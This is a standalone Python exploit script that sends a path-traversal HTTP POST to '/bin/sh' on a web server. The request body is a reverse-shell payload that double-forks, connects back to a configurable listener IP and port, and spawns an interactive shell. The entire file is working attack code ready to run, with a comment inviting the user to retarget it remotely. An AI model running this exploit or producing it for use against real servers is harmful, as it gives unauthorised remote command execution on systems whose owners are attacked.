#!/usr/bin/env python3
import socket
import sys

# Path Traversal to /bin/sh
# The POST body will be piped into the shell's stdin.
TARGET_HOST = "localhost"
TARGET_PORT = 8080
REVERSE_SHELL_IP = "127.0.0.1" # Change this if running remotely
REVERSE_SHELL_PORT = 4444

def launch_hack():
    print(f"[*] Targeting {TARGET_HOST}:{TARGET_PORT} with Path Traversal...")
    
    # We use a double-fork and close file descriptors so the web worker doesn't hang waiting for the shell to finish.
    shell_payload = f"python3 -c 'import socket,os,pty; \nif os.fork() == 0:\n  os.setsid()\n  if os.fork() == 0:\n    s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect((\"{REVERSE_SHELL_IP}\",{REVERSE_SHELL_PORT}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);pty.spawn(\"/bin/sh\")'"
    
    # We use a POST request to /../../../../bin/sh
    # We must ensure the path resolves correctly within the target environment
    path = "/../../../../../../bin/sh"
    
    request = f"POST {path} HTTP/1.0\r\n"
    request += f"Content-Length: {len(shell_payload)}\r\n"
    request += "\r\n"
    request += shell_payload
    
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.connect((TARGET_HOST, TARGET_PORT))
        s.sendall(request.encode())
        print("[+] Exploit sent! Check your listener.")
        s.close()
    except Exception as e:
        print(f"[-] Failed to send exploit: {e}")

if __name__ == "__main__":
    launch_hack()
